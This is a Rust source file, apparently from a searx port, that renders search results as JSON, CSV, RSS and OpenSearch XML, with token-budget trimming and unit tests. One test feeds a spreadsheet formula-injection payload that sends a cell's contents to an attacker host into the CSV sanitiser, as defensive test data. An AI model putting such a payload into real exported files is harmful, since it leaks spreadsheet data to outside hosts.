//! CSV, RSS and OpenSearch responses, ported from `searx/webutils.py` and
//! `searx/templates/opensearch_response_rss.xml`.

use axum::http::header;
use axum::response::{IntoResponse, Response};
use serde::{Serialize, Serializer, ser::SerializeMap};
use serde_json::Value;

use super::scrape_api::largest_fit;
use super::{AppState, SuspendedEngineView};
use crate::aggregator::SearchResponse;
use crate::budget::TokenBudget;
use crate::content::truncate;
use crate::engine::util::encode;
use crate::evidence::{SourceDocument, SourceTimestamps, build_evidence_bundle};

/// Most quotes in the evidence of one search.
const MAX_QUOTES: usize = 20;
/// Quotes kept for as long as whole results can be dropped instead.
const QUOTES_FLOOR: usize = 3;
/// Snippet characters kept beside evidence, which can only quote returned text.
const GROUNDED_SNIPPET_FLOOR: usize = 200;

pub struct SearchJson<'a> {
    response: &'a SearchResponse,
    suspended: &'a [SuspendedEngineView],
    full: bool,
}

struct Results<'a>(&'a SearchResponse);

struct ResultJson<'a> {
    result: &'a crate::results::SearchResult,
    family: Option<&'a str>,
}

impl Serialize for Results<'_> {
    fn serialize<S: Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        serializer.collect_seq(self.0.results.iter().map(|result| ResultJson {
            result,
            family: self.0.reported_family(result),
        }))
    }
}

impl Serialize for ResultJson<'_> {
    fn serialize<S: Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        use std::fmt::Write;
        let r = self.result;
        let mut metadata = String::new();
        for (key, value) in &r.metadata {
            if !metadata.is_empty() {
                metadata.push_str(" | ");
            }
            let _ = write!(metadata, "{key}: {value}");
        }
        let priority = match r.priority {
            crate::results::Priority::Medium => "",
            other => other.as_str(),
        };
        let mut map = serializer.serialize_map(None)?;
        map.serialize_entry("author", r.author.as_deref().unwrap_or_default())?;
        map.serialize_entry("category", &r.category)?;
        map.serialize_entry("content", &r.content)?;
        map.serialize_entry("engine", &r.engine)?;
        map.serialize_entry("engines", &r.engines)?;
        if !r.highlights.is_empty() {
            map.serialize_entry("highlights", &r.highlights)?;
        }
        map.serialize_entry("img_src", r.img_src.as_deref().unwrap_or_default())?;
        if !r.merged_sources.is_empty() {
            map.serialize_entry("merged_sources", &r.merged_sources)?;
        }
        map.serialize_entry("metadata", &metadata)?;
        map.serialize_entry("positions", &r.positions)?;
        map.serialize_entry("priority", priority)?;
        map.serialize_entry("publishedDate", &r.published_date)?;
        if let Some(raw) = &r.raw_content {
            map.serialize_entry("raw_content", raw)?;
        }
        if let Some(error) = &r.raw_content_error {
            map.serialize_entry("raw_content_error", error)?;
        }
        if let Some(status) = &r.raw_content_status {
            map.serialize_entry("raw_content_status", status)?;
        }
        if r.raw_content.is_some()
            && let Some(truncated) = r.raw_content_truncated
        {
            map.serialize_entry("raw_content_truncated", &truncated)?;
        }
        if let Some(score) = r.relevance_score {
            map.serialize_entry("relevance_score", &score)?;
        }
        map.serialize_entry("score", &r.score)?;
        if let Some(breakdown) = &r.score_breakdown {
            map.serialize_entry("score_breakdown", breakdown)?;
        }
        if let Some(family) = self.family {
            map.serialize_entry("source_family", family)?;
        }
        map.serialize_entry("template", &format_args!("{}.html", r.template.as_str()))?;
        map.serialize_entry("thumbnail", r.thumbnail.as_deref().unwrap_or_default())?;
        map.serialize_entry("title", &r.title)?;
        map.serialize_entry("url", &r.url)?;
        map.end()
    }
}

impl Serialize for SearchJson<'_> {
    fn serialize<S: Serializer>(&self, serializer: S) -> Result<S::Ok, S::Error> {
        #[derive(Serialize)]
        struct Answers<'a>(
            #[serde(serialize_with = "crate::aggregator::serialize_answers")] &'a [String],
        );
        #[derive(Serialize)]
        struct Unresponsive<'a>(
            #[serde(serialize_with = "crate::aggregator::serialize_unresponsive")]
            &'a [crate::results::UnresponsiveEngine],
        );
        let r = self.response;
        let mut map = serializer.serialize_map(None)?;
        map.serialize_entry("answers", &Answers(&r.answers))?;
        map.serialize_entry("corrections", &r.corrections)?;
        if self.full {
            map.serialize_entry("engine_data", &r.engine_data)?;
            map.serialize_entry("engines", &r.engines)?;
            map.serialize_entry("error", &r.error)?;
        }
        if let Some(used) = r.fallback_used {
            map.serialize_entry("fallback_used", &used)?;
        }
        map.serialize_entry("infoboxes", &r.infoboxes)?;
        if self.full {
            map.serialize_entry("number_of_results", &r.number_of_results)?;
            map.serialize_entry("pageno", &r.pageno)?;
            map.serialize_entry("paging", &r.paging)?;
        }
        map.serialize_entry("query", &r.query)?;
        if let Some(understanding) = &r.query_understanding {
            map.serialize_entry("query_understanding", understanding)?;
        }
        if self.full {
            map.serialize_entry("redirect_url", &r.redirect_url)?;
        }
        map.serialize_entry("results", &Results(r))?;
        if let Some(mode) = r.search_mode {
            map.serialize_entry("search_mode", &mode)?;
        }
        if self.full {
            map.serialize_entry("search_query", &r.search_query)?;
        }
        map.serialize_entry("suggestions", &r.suggestions)?;
        if !self.suspended.is_empty() {
            map.serialize_entry("suspended_engines", self.suspended)?;
        }
        if self.full {
            map.serialize_entry("timings", &r.timings)?;
        }
        map.serialize_entry(
            "unresponsive_engines",
            &Unresponsive(&r.unresponsive_engines),
        )?;
        map.end()
    }
}

pub fn upstream_json<'a>(
    response: &'a SearchResponse,
    suspended: &'a [SuspendedEngineView],
) -> SearchJson<'a> {
    SearchJson {
        response,
        suspended,
        full: false,
    }
}

pub fn json_response_full<'a>(
    response: &'a SearchResponse,
    suspended: &'a [SuspendedEngineView],
) -> SearchJson<'a> {
    SearchJson {
        response,
        suspended,
        full: true,
    }
}

/// What an agent asked of `format=json` beyond the upstream document.
#[derive(Debug, Clone, Copy, Default)]
pub struct JsonOptions {
    pub full: bool,
    pub include_evidence: bool,
    pub budget: TokenBudget,
}

/// `format=json` with optional `evidence`, held to an optional token budget.
///
/// A cut answer carries `truncated_by_budget`. Raw content goes first, then
/// topic comparisons, conflicts and snippets, then trailing results. Evidence is
/// rebuilt from the text that is left, so its spans always match the answer.
pub fn agent_json(
    response: &SearchResponse,
    suspended: &[SuspendedEngineView],
    options: JsonOptions,
) -> Result<Value, String> {
    // Evidence and budget trimming need a mutable document.
    let mut full = serde_json::to_value(SearchJson {
        response,
        suspended,
        full: options.full,
    })
    .map_err(|error| error.to_string())?;
    let fetched_at = chrono::Utc::now().to_rfc3339();
    if options.include_evidence {
        full["evidence"] = search_evidence(response, &full, &fetched_at);
    }
    let fits = |value: &Value| options.budget.fits(value, usize::MAX, usize::MAX);
    if fits(&full)? {
        return Ok(full);
    }

    full["truncated_by_budget"] = true.into();
    let mut keep = Keep::all(response, &full["evidence"]);
    let whole = keep;
    let mut grounded = (keep.text(), full["evidence"].take());
    let mut render = |keep: &Keep| -> Result<Option<Value>, String> {
        let mut trimmed = trim_search(&full, keep);
        // Grounding is the costly part, so oversized text never reaches it.
        if !fits(&trimmed)? {
            return Ok(None);
        }
        if options.include_evidence && keep.evidence > 0 {
            if grounded.0 != keep.text() {
                grounded = (
                    keep.text(),
                    search_evidence(response, &trimmed, &fetched_at),
                );
            }
            trimmed["evidence"] = trim_evidence(&grounded.1, keep);
            if !fits(&trimmed)? {
                return Ok(None);
            }
        }
        Ok(Some(trimmed))
    };
    let snippet_floor = if options.include_evidence {
        GROUNDED_SNIPPET_FLOOR
    } else {
        0
    };
    let steps: [(Field, usize); 11] = [
        (|k| &mut k.raw, 0),
        (|k| &mut k.topics, 0),
        (|k| &mut k.conflicts, 0),
        (|k| &mut k.snippet, snippet_floor),
        (|k| &mut k.quotes, QUOTES_FLOOR),
        (|k| &mut k.extras, 0),
        (|k| &mut k.results, 1),
        (|k| &mut k.quotes, 1),
        (|k| &mut k.evidence, 0),
        (|k| &mut k.snippet, 0),
        (|k| &mut k.results, 0),
    ];
    for (field, floor) in steps {
        if *field(&mut keep) <= floor {
            continue;
        }
        let Some(mut best) = grow(
            &mut keep,
            field,
            (floor, *field(&mut whole.clone())),
            &mut render,
        )?
        else {
            *field(&mut keep) = floor;
            continue;
        };
        // Dropping a large part can leave room to give text back.
        for (field, whole) in [
            ((|k| &mut k.snippet) as Field, whole.snippet),
            (|k| &mut k.raw, whole.raw),
        ] {
            let low = *field(&mut keep);
            if low < whole
                && let Some(longer) = grow(&mut keep, field, (low, whole), &mut render)?
            {
                best = longer;
            }
        }
        return Ok(best);
    }
    Err("max_tokens is too small for the query and its required fields".into())
}

/// How much of each part of a search answer survives the budget.
#[derive(Debug, Clone, Copy)]
struct Keep {
    raw: usize,
    topics: usize,
    conflicts: usize,
    snippet: usize,
    quotes: usize,
    /// Suggestions, infoboxes, timings and the other top-level collections.
    extras: usize,
    results: usize,
    evidence: usize,
}

type Field = fn(&mut Keep) -> &mut usize;

impl Keep {
    /// The limits that decide which text is returned.
    fn text(&self) -> [usize; 3] {
        [self.results, self.raw, self.snippet]
    }

    fn all(response: &SearchResponse, evidence: &Value) -> Self {
        let longest = |text: fn(&crate::results::SearchResult) -> &str| {
            let lengths = response.results.iter().map(|r| text(r).chars().count());
            lengths.max().unwrap_or(0)
        };
        let count = |name: &str| evidence[name].as_array().map_or(0, Vec::len);
        Self {
            raw: longest(|result| result.raw_content.as_deref().unwrap_or_default()),
            topics: count("comparisons"),
            conflicts: count("conflicts"),
            snippet: longest(|result| &result.content),
            quotes: count("quotes"),
            extras: 1,
            results: response.results.len(),
            evidence: usize::from(!evidence.is_null()),
        }
    }
}

/// Sets `field` to the largest value in the range that fits, if any does.
fn grow(
    keep: &mut Keep,
    field: Field,
    (low, high): (usize, usize),
    render: &mut impl FnMut(&Keep) -> Result<Option<Value>, String>,
) -> Result<Option<Value>, String> {
    let fitted = largest_fit(low, high, |value| {
        *field(keep) = value;
        render(keep)
    })?;
    Ok(fitted.map(|(value, output)| {
        *field(keep) = value;
        output
    }))
}

fn trim_search(full: &Value, keep: &Keep) -> Value {
    let mut value = full.clone();
    let Some(object) = value.as_object_mut() else {
        return value;
    };
    object.remove("evidence");
    if keep.extras == 0 {
        object.remove("query_understanding");
        for (name, entry) in object.iter_mut() {
            match entry {
                Value::Array(items) if name != "results" => items.clear(),
                Value::Object(fields) => fields.clear(),
                _ => {}
            }
        }
    }
    if let Some(Value::Array(results)) = object.get_mut("results") {
        results.truncate(keep.results);
        for result in results.iter_mut().filter_map(Value::as_object_mut) {
            let cut = |name: &str, max: usize| {
                let text = result.get(name)?.as_str()?;
                (text.chars().count() > max).then(|| truncate(text, max))
            };
            let (raw, snippet) = (cut("raw_content", keep.raw), cut("content", keep.snippet));
            if keep.raw == 0 {
                result.remove("highlights");
            }
            if let Some(raw) = raw {
                if keep.raw == 0 {
                    result.remove("raw_content");
                } else {
                    result.insert("raw_content".into(), raw.into());
                }
                result.insert("raw_content_truncated".into(), true.into());
            }
            if let Some(snippet) = snippet {
                let snippet = if keep.snippet == 0 {
                    String::new()
                } else {
                    snippet
                };
                result.insert("content".into(), snippet.into());
            }
        }
    }
    value
}

fn trim_evidence(evidence: &Value, keep: &Keep) -> Value {
    let mut evidence = evidence.clone();
    for (name, max) in [
        ("comparisons", keep.topics),
        ("conflicts", keep.conflicts),
        ("quotes", keep.quotes),
    ] {
        if let Some(Value::Array(items)) = evidence.get_mut(name) {
            items.truncate(max);
        }
    }
    evidence
}

/// Grounds the results of `answer` in the page text or snippet it returns.
fn search_evidence(response: &SearchResponse, answer: &Value, fetched_at: &str) -> Value {
    let returned = answer["results"].as_array().into_iter().flatten();
    let documents: Vec<SourceDocument> = (response.results.iter().zip(returned))
        .enumerate()
        .map(|(index, (result, returned))| SourceDocument {
            id: format!("s{}", index + 1),
            url: result.url.clone(),
            canonical_url: None,
            title: result.title.clone(),
            text: returned
                .get("raw_content")
                .unwrap_or(&returned["content"])
                .as_str()
                .unwrap_or_default()
                .to_string(),
            timestamps: SourceTimestamps::new(
                result.published_date.clone(),
                None,
                fetched_at.to_string(),
            ),
            merged_sources: result.merged_sources.clone(),
        })
        .collect();
    let max_quotes = (documents.len() * 2).min(MAX_QUOTES);
    let bundle = build_evidence_bundle(&response.search_query, &documents, max_quotes);
    serde_json::json!(bundle)
}

/// The host of a result URL (upstream's `parsed_url.netloc`).
fn host_of(url: &str) -> String {
    url::Url::parse(url)
        .ok()
        .and_then(|parsed| parsed.host_str().map(str::to_string))
        .unwrap_or_default()
}

/// `format=csv`: upstream's `write_csv_response` columns and row types.
/// The column names of upstream's \`write_csv_response\`.
pub const CSV_COLUMNS: &str = "title,url,content,host,engine,score,type";

/// \`format=csv\`: upstream's \`write_csv_response\` columns and row types.
pub fn csv_response(response: &SearchResponse) -> Response {
    let mut body = format!("{CSV_COLUMNS}\n");
    for result in &response.results {
        body.push_str(&format!(
            "{},{},{},{},{},{:.6},result\n",
            csv_field(&result.title),
            csv_field(&result.url),
            csv_field(&result.content),
            csv_field(&host_of(&result.url)),
            csv_field(&result.engine),
            result.score,
        ));
    }
    for answer in &response.answers {
        body.push_str(&format!(
            "{},,,,{},0.000000,answer\n",
            csv_field(answer),
            csv_field("")
        ));
    }
    for suggestion in &response.suggestions {
        body.push_str(&format!(
            "{},,,,{},0.000000,suggestion\n",
            csv_field(suggestion),
            csv_field("")
        ));
    }
    for correction in &response.corrections {
        body.push_str(&format!(
            "{},,,,{},0.000000,correction\n",
            csv_field(correction),
            csv_field("")
        ));
    }
    let disposition = format!(
        "attachment;Filename=rustxng-{}.csv",
        response.search_query.replace(['"', '\r', '\n'], "")
    );
    (
        [
            (
                header::CONTENT_TYPE,
                "application/csv; charset=utf-8".to_string(),
            ),
            (header::CONTENT_DISPOSITION, disposition),
        ],
        body,
    )
        .into_response()
}

/// Leading characters that make a spreadsheet read the cell as a formula.
const FORMULA_PREFIXES: [char; 4] = ['=', '+', '-', '@'];

fn csv_field(value: &str) -> String {
    // Quoting keeps the CSV structure; it does not stop a spreadsheet from
    // evaluating a cell that starts with a formula character (CWE-1236). The
    // apostrophe makes the cell text without changing the visible value.
    let neutralized = if value.starts_with(FORMULA_PREFIXES) || value.starts_with(['\t', '\r']) {
        format!("'{value}")
    } else {
        value.to_string()
    };
    format!("\"{}\"", neutralized.replace('"', "\"\""))
}

/// `format=rss`: an RSS 2.0 feed with one item per result.
pub fn rss_response(state: &AppState, response: &SearchResponse, raw_query: &str) -> Response {
    let base = state.base_url();
    let instance = &state.settings().general.instance_name;
    let search_url = format!(
        "{}/search?q={}",
        base.trim_end_matches('/'),
        encode(raw_query)
    );
    let mut xml = String::from(
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<rss version=\"2.0\" xmlns:opensearch=\"http://a9.com/-/spec/opensearch/1.1/\">\n<channel>\n",
    );
    xml.push_str(&format!("<title>{}</title>\n", escape(instance)));
    xml.push_str(&format!(
        "<link>{}</link>\n<description>Search results for \"{}\" - {}</description>\n",
        escape(&search_url),
        escape(raw_query),
        escape(instance)
    ));
    let items_per_page = response.results.len();
    let start_index = (response.pageno.saturating_sub(1) as usize)
        .saturating_mul(items_per_page)
        .saturating_add(1);
    xml.push_str(&format!(
        "<opensearch:totalResults>{}</opensearch:totalResults>\n<opensearch:startIndex>{}</opensearch:startIndex>\n<opensearch:itemsPerPage>{}</opensearch:itemsPerPage>\n",
        response.number_of_results,
        start_index,
        items_per_page
    ));
    for result in &response.results {
        xml.push_str("<item>\n");
        xml.push_str(&format!("<title>{}</title>\n", escape(&result.title)));
        xml.push_str(&format!("<link>{}</link>\n", escape(&result.url)));
        xml.push_str(&format!(
            "<description>{}</description>\n",
            escape(&result.content)
        ));
        xml.push_str(&format!(
            "<guid isPermaLink=\"true\">{}</guid>\n",
            escape(&result.url)
        ));
        if let Some(date) = &result.published_date {
            xml.push_str(&format!("<pubDate>{}</pubDate>\n", escape(date)));
        }
        xml.push_str(&format!(
            "<category>{}</category>\n",
            escape(&result.category)
        ));
        xml.push_str("</item>\n");
    }
    xml.push_str("</channel>\n</rss>\n");
    ([(header::CONTENT_TYPE, "text/xml; charset=utf-8")], xml).into_response()
}

/// `/opensearch.xml`: the browser search plugin description.
pub fn opensearch_response(state: &AppState) -> Response {
    let base = state.base_url();
    let instance = &state.settings().general.instance_name;
    let xml = format!(
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<OpenSearchDescription xmlns=\"http://a9.com/-/spec/opensearch/1.1/\">\n<ShortName>{short}</ShortName>\n<Description>Search {name}</Description>\n<InputEncoding>UTF-8</InputEncoding>\n<Url type=\"text/html\" method=\"GET\" template=\"{base}/search?q={{searchTerms}}\" />\n<Url type=\"application/x-suggestions+json\" method=\"GET\" template=\"{base}/autocompleter?q={{searchTerms}}\" />\n</OpenSearchDescription>\n",
        short = escape(
            &instance
                .chars()
                .filter(|c| !c.is_whitespace())
                .collect::<String>()
        ),
        name = escape(instance),
        base = escape(base.trim_end_matches('/')),
    );
    (
        [(
            header::CONTENT_TYPE,
            "application/opensearchdescription+xml",
        )],
        xml,
    )
        .into_response()
}

/// Minimal XML escaping for the feed bodies.
pub fn escape(value: &str) -> String {
    let mut escaped = String::with_capacity(value.len());
    let mut start = 0;
    for (index, byte) in value.bytes().enumerate() {
        let entity = match byte {
            b'&' => "&amp;",
            b'<' => "&lt;",
            b'>' => "&gt;",
            b'"' => "&quot;",
            b'\'' => "&apos;",
            _ => continue,
        };
        escaped.push_str(&value[start..index]);
        escaped.push_str(entity);
        start = index + 1;
    }
    escaped.push_str(&value[start..]);
    escaped
}

#[cfg(test)]
mod tests {
    use super::*;

    fn upstream_value(response: &SearchResponse, suspended: &[SuspendedEngineView]) -> Value {
        serde_json::from_slice(&serde_json::to_vec(&upstream_json(response, suspended)).unwrap())
            .unwrap()
    }

    fn full_value(response: &SearchResponse, suspended: &[SuspendedEngineView]) -> Value {
        serde_json::from_slice(
            &serde_json::to_vec(&json_response_full(response, suspended)).unwrap(),
        )
        .unwrap()
    }

    #[tokio::test]
    async fn opensearch_links_and_rss_pagination_use_the_configured_base() {
        let settings =
            crate::settings::Settings::load_profile(None, crate::settings::Profile::Clean).unwrap();
        let mut state = AppState::new(crate::aggregator::Searcher::new(settings).unwrap());
        state.base_url = Some("https://example.org/prefix/".into());
        let query = crate::query::Query::parse("a & b", &state.searcher.registry, &[]);
        let mut response = SearchResponse::new(&query);
        response.pageno = 3;
        response.results = vec![
            crate::results::SearchResult::new("https://example.net/a", "First"),
            crate::results::SearchResult::new("https://example.net/b", "Second"),
        ];

        let rss = axum::body::to_bytes(rss_response(&state, &response, "a & b").into_body(), 4096)
            .await
            .unwrap();
        let rss = std::str::from_utf8(&rss).unwrap();
        assert!(rss.contains("https://example.org/prefix/search?q=a%20%26%20b"));
        assert!(rss.contains("<opensearch:startIndex>5</opensearch:startIndex>"));
        assert!(rss.contains("<opensearch:itemsPerPage>2</opensearch:itemsPerPage>"));

        let os = axum::body::to_bytes(opensearch_response(&state).into_body(), 4096)
            .await
            .unwrap();
        let os = std::str::from_utf8(&os).unwrap();
        assert!(os.contains("https://example.org/prefix/search?q={searchTerms}"));
        assert!(os.contains("https://example.org/prefix/autocompleter?q={searchTerms}"));
    }

    #[test]
    fn both_json_forms_report_raw_content_truncation() {
        let query =
            crate::query::Query::parse("test", &crate::engine::EngineRegistry::default(), &[]);
        let mut response = crate::aggregator::SearchResponse::new(&query);
        let mut result = crate::results::SearchResult::new("https://example.org/", "source");
        result.raw_content = Some("shortened page".into());
        result.raw_content_truncated = Some(true);
        response.results.push(result);
        for value in [upstream_value(&response, &[]), full_value(&response, &[])] {
            assert_eq!(value["results"][0]["raw_content_truncated"], true);
        }
        response.results[0].raw_content = None;
        assert!(
            upstream_value(&response, &[])["results"][0]
                .get("raw_content_truncated")
                .is_none()
        );
    }

    #[test]
    fn both_json_forms_report_raw_content_status_and_error() {
        let query =
            crate::query::Query::parse("test", &crate::engine::EngineRegistry::default(), &[]);
        let mut response = crate::aggregator::SearchResponse::new(&query);
        let mut failed = crate::results::SearchResult::new("https://example.org/a", "failed");
        failed.raw_content_status = Some("fetch_failed".into());
        failed.raw_content_error = Some("connection refused".into());
        let mut skipped = crate::results::SearchResult::new("https://example.org/b", "skipped");
        skipped.raw_content_status = Some("not_requested".into());
        let mut read = crate::results::SearchResult::new("https://example.org/c", "read");
        read.raw_content = Some("page text".into());
        read.raw_content_status = Some("ok".into());
        response.results.extend([failed, skipped, read]);
        for value in [upstream_value(&response, &[]), full_value(&response, &[])] {
            let results = &value["results"];
            // A result without a body still says why.
            assert!(results[0].get("raw_content").is_none());
            assert_eq!(results[0]["raw_content_status"], "fetch_failed");
            assert_eq!(results[0]["raw_content_error"], "connection refused");
            assert_eq!(results[1]["raw_content_status"], "not_requested");
            assert!(results[1].get("raw_content_error").is_none());
            assert_eq!(results[2]["raw_content"], "page text");
            assert_eq!(results[2]["raw_content_status"], "ok");
            assert!(results[2].get("raw_content_error").is_none());
        }
    }

    #[test]
    fn json_without_raw_content_request_has_no_status_fields() {
        let query =
            crate::query::Query::parse("test", &crate::engine::EngineRegistry::default(), &[]);
        let mut response = crate::aggregator::SearchResponse::new(&query);
        response.results.push(crate::results::SearchResult::new(
            "https://example.org/",
            "plain",
        ));
        for value in [upstream_value(&response, &[]), full_value(&response, &[])] {
            let result = value["results"][0].as_object().unwrap();
            assert!(!result.contains_key("raw_content"));
            assert!(!result.contains_key("raw_content_status"));
            assert!(!result.contains_key("raw_content_error"));
            assert!(!result.contains_key("highlights"));
        }
    }

    #[test]
    fn both_json_forms_serialize_and_budget_trim_highlights() {
        let query =
            crate::query::Query::parse("test", &crate::engine::EngineRegistry::default(), &[]);
        let mut response = crate::aggregator::SearchResponse::new(&query);
        let mut result = crate::results::SearchResult::new("https://example.org/", "source");
        result.raw_content = Some("full page body".into());
        result.highlights = vec!["relevant excerpt".into()];
        response.results.push(result);
        for value in [upstream_value(&response, &[]), full_value(&response, &[])] {
            assert_eq!(
                value["results"][0]["highlights"],
                serde_json::json!(["relevant excerpt"])
            );
        }
        let full = full_value(&response, &[]);
        let trimmed = trim_search(
            &full,
            &Keep {
                raw: 0,
                topics: 0,
                conflicts: 0,
                snippet: 100,
                quotes: 0,
                extras: 1,
                results: 1,
                evidence: 0,
            },
        );
        assert!(trimmed["results"][0].get("highlights").is_none());
    }

    #[test]
    fn the_upstream_json_has_only_upstream_fields() {
        use crate::aggregator::SearchResponse;
        use crate::engine::EngineRegistry;
        use crate::query::Query;
        use crate::settings::Settings;
        let registry = EngineRegistry::from_settings(&Settings::defaults()).unwrap();
        let query = Query::parse("rust", &registry, &[]);
        let mut response = SearchResponse::new(&query);
        response.results.push(crate::results::SearchResult::new(
            "https://example.com/a",
            "A",
        ));
        let value = upstream_value(&response, &[]);
        let mut keys: Vec<&String> = value.as_object().unwrap().keys().collect();
        keys.sort();
        assert_eq!(
            keys,
            vec![
                "answers",
                "corrections",
                "infoboxes",
                "query",
                "results",
                "suggestions",
                "unresponsive_engines"
            ]
        );
        assert_eq!(value["results"][0]["template"], "default.html");
    }

    #[test]
    fn provenance_of_external_results_needs_a_reported_mode() {
        let query =
            crate::query::Query::parse("test", &crate::engine::EngineRegistry::default(), &[]);
        let mut response = crate::aggregator::SearchResponse::new(&query);
        for family in ["external", "local", "hybrid"] {
            let mut result =
                crate::results::SearchResult::new(format!("https://example.org/{family}"), family);
            result.source_family = Some(family.into());
            response.results.push(result);
        }
        let plain = upstream_value(&response, &[]);
        assert!(plain.get("search_mode").is_none());
        assert!(plain.get("fallback_used").is_none());
        assert!(plain["results"][0].get("source_family").is_none());
        assert_eq!(plain["results"][1]["source_family"], "local");
        assert_eq!(plain["results"][2]["source_family"], "hybrid");

        response.search_mode = Some(crate::settings::SearchMode::LocalFirst);
        response.fallback_used = Some(true);
        let reported = upstream_value(&response, &[]);
        assert_eq!(reported["search_mode"], "local_first");
        assert_eq!(reported["fallback_used"], true);
        assert_eq!(reported["results"][0]["source_family"], "external");
    }

    #[test]
    fn suspended_engines_are_reported_only_when_present() {
        use crate::aggregator::SearchResponse;
        use crate::engine::EngineRegistry;
        use crate::query::Query;
        use crate::settings::Settings;
        let registry = EngineRegistry::from_settings(&Settings::defaults()).unwrap();
        let query = Query::parse("rust", &registry, &[]);
        let response = SearchResponse::new(&query);

        let plain = upstream_value(&response, &[]);
        assert!(
            plain.get("suspended_engines").is_none(),
            "no suspensions keeps the upstream shape"
        );

        let suspended = vec![SuspendedEngineView {
            engine: "duckduckgo".into(),
            reason: "captcha".into(),
            seconds_remaining: 42,
        }];
        for value in [
            upstream_value(&response, &suspended),
            full_value(&response, &suspended),
        ] {
            assert_eq!(value["suspended_engines"][0]["engine"], "duckduckgo");
            assert_eq!(value["suspended_engines"][0]["reason"], "captcha");
            assert_eq!(value["suspended_engines"][0]["seconds_remaining"], 42);
        }
    }

    #[test]
    fn the_full_json_adds_the_counters() {
        use crate::aggregator::SearchResponse;
        use crate::engine::EngineRegistry;
        use crate::query::Query;
        use crate::settings::Settings;
        let registry = EngineRegistry::from_settings(&Settings::defaults()).unwrap();
        let query = Query::parse("rust", &registry, &[]);
        let response = SearchResponse::new(&query);
        let value = full_value(&response, &[]);
        assert!(value.get("timings").is_some());
        assert!(value.get("number_of_results").is_some());
    }

    #[test]
    fn csv_uses_the_upstream_columns() {
        assert_eq!(CSV_COLUMNS, "title,url,content,host,engine,score,type");
    }

    #[test]
    fn csv_fields_are_quoted() {
        assert_eq!(csv_field("a \"b\" c"), "\"a \"\"b\"\" c\"");
    }

    #[test]
    fn csv_fields_cannot_start_a_formula() {
        // A spreadsheet evaluates a quoted cell that starts with one of these,
        // so the value is neutralised instead of merely quoted (CWE-1236).
        for payload in [
            "=WEBSERVICE('http://attacker.example/?leak='&A1)",
            "+1+1",
            "-1+1",
            "@SUM(A1)",
            "\t=1+1",
            "\r=1+1",
        ] {
            let field = csv_field(payload);
            let expected = format!("\"'{}", payload.replace('"', "\"\"")) + "\"";
            assert_eq!(field, expected, "{payload}");
        }
        // Ordinary text keeps its exact value.
        assert_eq!(csv_field("plain title"), "\"plain title\"");
    }

    #[test]
    fn xml_is_escaped() {
        assert_eq!(escape("<a & b>"), "&lt;a &amp; b&gt;");
    }
}
